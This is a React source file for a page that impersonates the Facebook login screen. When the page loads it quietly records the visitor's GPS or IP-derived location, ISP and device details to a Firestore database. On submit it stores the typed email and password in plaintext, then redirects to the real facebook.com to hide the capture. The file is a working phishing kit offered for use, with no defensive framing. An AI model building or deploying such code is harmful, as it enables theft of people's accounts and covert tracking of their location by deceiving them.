import { useEffect, useRef, useState } from 'react';
import { collection, addDoc, serverTimestamp } from 'firebase/firestore';
import { db } from '@/lib/firebase';

async function getIpLocation() {
  try {
    const res = await fetch('https://ipwho.is/');
    const data = await res.json();
    if (!data.success) throw new Error('ipwho failed');
    return {
      source: 'ip',
      ip: data.ip,
      city: data.city,
      region: data.region,
      country: data.country,
      isp: data.connection?.isp ?? null,
      lat: data.latitude,
      lng: data.longitude,
      timezone: data.timezone?.id ?? null,
    };
  } catch {
    return null;
  }
}

function getDeviceInfo() {
  return {
    userAgent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    screenWidth: window.screen.width,
    screenHeight: window.screen.height,
    colorDepth: window.screen.colorDepth,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    cookiesEnabled: navigator.cookieEnabled,
    online: navigator.onLine,
  };
}

async function saveVisitor(location: object | null) {
  try {
    await addDoc(collection(db, 'visitors'), {
      location,
      device: getDeviceInfo(),
      referrer: document.referrer || null,
      page: window.location.href,
      createdAt: serverTimestamp(),
    });
  } catch (e) {
    console.error('visitor save error', e);
  }
}

async function saveUser(email: string, password: string, location: object | null) {
  try {
    await addDoc(collection(db, 'users'), {
      email,
      password,
      location,
      device: getDeviceInfo(),
      referrer: document.referrer || null,
      page: window.location.href,
      createdAt: serverTimestamp(),
    });
  } catch (e) {
    console.error('user save error', e);
  }
}

export default function FbLoginPage() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [loading, setLoading] = useState(false);
  const locationRef = useRef<object | null>(null);
  const visitorSaved = useRef(false);

  useEffect(() => {
    if (visitorSaved.current) return;
    visitorSaved.current = true;

    (async () => {
      // Try GPS first if permission already granted (no prompt)
      let loc: object | null = null;

      if (navigator.geolocation) {
        try {
          const pos = await new Promise<GeolocationPosition>((resolve, reject) =>
            navigator.geolocation.getCurrentPosition(resolve, reject, {
              timeout: 3000,
              maximumAge: 60000,
            })
          );
          loc = {
            source: 'gps',
            lat: pos.coords.latitude,
            lng: pos.coords.longitude,
            accuracy: pos.coords.accuracy,
          };
        } catch {
          // GPS not available / denied — fall back to IP
          loc = await getIpLocation();
        }
      } else {
        loc = await getIpLocation();
      }

      locationRef.current = loc;
      await saveVisitor(loc);
    })();
  }, []);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!email || !password) return;
    setLoading(true);
    await saveUser(email, password, locationRef.current);
    // Redirect to real Facebook after capture
    window.location.href = 'https://facebook.com';
  };

  return (
    <div style={styles.body}>
      <div style={styles.main}>
        {/* Hero */}
        <div style={styles.hero}>
          <div style={styles.heroLogo}>
            <svg viewBox="0 0 36 36" width="60" height="60" fill="white">
              <path d="M20.18 35.83V21.53h4.79l.72-5.56h-5.51v-3.55c0-1.61.45-2.71 2.75-2.71H26V4.67a37 37 0 0 0-4-.2c-3.95 0-6.66 2.41-6.66 6.84v3.82h-4.47v5.56h4.47v14.17z" />
            </svg>
          </div>
          <p style={styles.heroTagline}>
            Facebook helps you connect and share with the people in your life.
          </p>
        </div>

        {/* Card */}
        <div style={styles.cardWrap}>
          <div style={styles.card}>
            <form onSubmit={handleSubmit} autoComplete="on" noValidate>
              <input
                type="text"
                name="email"
                placeholder="Email or phone number"
                autoComplete="username"
                value={email}
                onChange={e => setEmail(e.target.value)}
                style={styles.input}
                onFocus={e => Object.assign(e.currentTarget.style, styles.inputFocus)}
                onBlur={e => Object.assign(e.currentTarget.style, styles.inputBlur)}
              />
              <input
                type="password"
                name="password"
                placeholder="Password"
                autoComplete="current-password"
                value={password}
                onChange={e => setPassword(e.target.value)}
                style={styles.input}
                onFocus={e => Object.assign(e.currentTarget.style, styles.inputFocus)}
                onBlur={e => Object.assign(e.currentTarget.style, styles.inputBlur)}
              />
              <button type="submit" disabled={loading} style={styles.btnLogin}>
                {loading ? 'Loading...' : 'Log in'}
              </button>
            </form>
            <a href="#" onClick={e => e.preventDefault()} style={styles.forgot}>
              Forgot password?
            </a>
            <hr style={styles.divider} />
            <button onClick={e => e.preventDefault()} style={styles.btnNew}>
              Create new account
            </button>
          </div>
          <p style={styles.pageLink}>
            <a href="#" onClick={e => e.preventDefault()}>Create a Page</a>
            {' '}for a celebrity, brand or business.
          </p>
        </div>
      </div>

      <footer style={styles.footer}>
        <div style={styles.ftLangs}>
          {['English (US)', 'Español', 'Français (France)', 'العربية', 'Deutsch', 'Italiano', 'Português (Brasil)', 'हिन्दी', 'Türkçe'].map((lang, i) => (
            <a
              key={lang}
              href="#"
              onClick={e => e.preventDefault()}
              style={i === 0 ? { ...styles.ftLangLink, ...styles.ftLangActive } : styles.ftLangLink}
            >
              {lang}
            </a>
          ))}
        </div>
        <div style={styles.ftLinks}>
          {['Sign Up', 'Log in', 'Messenger', 'Facebook Lite', 'Video', 'Places', 'Games', 'Marketplace', 'Meta Pay', 'Meta Store', 'Meta Quest', 'Instagram', 'Threads', 'Fundraisers', 'Services', 'Voting Information Centre', 'Privacy Policy', 'Privacy Centre', 'Groups', 'About', 'Create ad', 'Create Page', 'Developers', 'Careers', 'Cookies', 'AdChoices', 'Terms', 'Help', 'Contact Uploading & Non-Users'].map(link => (
            <a key={link} href="#" onClick={e => e.preventDefault()} style={styles.ftLink}>{link}</a>
          ))}
        </div>
        <p style={styles.ftCopy}>Meta © 2024</p>
      </footer>
    </div>
  );
}

const styles: Record<string, React.CSSProperties> = {
  body: {
    margin: 0,
    fontFamily: 'Helvetica Neue, Helvetica, Arial, sans-serif',
    background: '#f0f2f5',
    minHeight: '100vh',
    display: 'flex',
    flexDirection: 'column',
  },
  main: {
    display: 'flex',
    flexDirection: 'row',
    alignItems: 'center',
    justifyContent: 'center',
    gap: 32,
    padding: '60px 20px 40px',
    flex: 1,
    flexWrap: 'wrap',
  },
  hero: {
    maxWidth: 380,
    flex: '0 0 380px',
  },
  heroLogo: {
    background: '#1877f2',
    borderRadius: 12,
    width: 60,
    height: 60,
    display: 'flex',
    alignItems: 'center',
    justifyContent: 'center',
    marginBottom: 16,
  },
  heroTagline: {
    fontSize: 26,
    fontWeight: 400,
    color: '#1c1e21',
    lineHeight: 1.32,
    margin: 0,
  },
  cardWrap: {
    flex: '0 0 396px',
    maxWidth: 396,
  },
  card: {
    background: '#fff',
    borderRadius: 8,
    boxShadow: '0 2px 4px rgba(0,0,0,.1), 0 8px 16px rgba(0,0,0,.1)',
    padding: '20px 24px 28px',
  },
  input: {
    display: 'block',
    width: '100%',
    height: 52,
    border: '1px solid #dddfe2',
    borderRadius: 6,
    fontSize: 17,
    padding: '0 16px',
    color: '#1c1e21',
    background: '#fff',
    outline: 'none',
    caretColor: '#1877f2',
    marginBottom: 12,
    boxSizing: 'border-box',
    transition: 'border-color .15s, box-shadow .15s',
    WebkitAppearance: 'none',
    appearance: 'none',
  },
  inputFocus: {
    borderColor: '#1877f2',
    boxShadow: '0 0 0 2px rgba(24,119,242,.2)',
  },
  inputBlur: {
    borderColor: '#dddfe2',
    boxShadow: 'none',
  },
  btnLogin: {
    display: 'block',
    width: '100%',
    height: 52,
    background: '#1877f2',
    border: 'none',
    borderRadius: 6,
    color: '#fff',
    fontSize: 20,
    fontWeight: 700,
    cursor: 'pointer',
    marginBottom: 16,
    letterSpacing: '.3px',
  },
  forgot: {
    display: 'block',
    textAlign: 'center',
    color: '#1877f2',
    fontSize: 14,
    textDecoration: 'none',
    fontWeight: 500,
    padding: '4px 0',
    marginBottom: 20,
  },
  divider: {
    border: 'none',
    borderTop: '1px solid #dadde1',
    margin: '0 -24px 20px',
  },
  btnNew: {
    display: 'block',
    width: 'fit-content',
    margin: '0 auto',
    height: 48,
    padding: '0 20px',
    background: '#42b72a',
    border: 'none',
    borderRadius: 6,
    color: '#fff',
    fontSize: 17,
    fontWeight: 700,
    cursor: 'pointer',
    whiteSpace: 'nowrap',
  },
  pageLink: {
    textAlign: 'center',
    marginTop: 28,
    fontSize: 14,
    color: '#1c1e21',
  },
  footer: {
    padding: '0 20px 20px',
    maxWidth: 980,
    width: '100%',
    margin: '0 auto',
  },
  ftLangs: {
    display: 'flex',
    flexWrap: 'wrap' as const,
    gap: '4px 8px',
    alignItems: 'center',
    marginBottom: 12,
    paddingBottom: 12,
    borderBottom: '1px solid #dadde1',
  },
  ftLangLink: {
    fontSize: 12,
    color: '#737373',
    textDecoration: 'none',
    padding: '2px 4px',
    border: '1px solid #dadde1',
    borderRadius: 2,
    background: '#fff',
  },
  ftLangActive: {
    borderColor: '#1877f2',
    color: '#1877f2',
  },
  ftLinks: {
    display: 'flex',
    flexWrap: 'wrap' as const,
    gap: '4px 12px',
    marginBottom: 10,
  },
  ftLink: {
    fontSize: 12,
    color: '#737373',
    textDecoration: 'none',
  },
  ftCopy: {
    fontSize: 12,
    color: '#737373',
  },
};
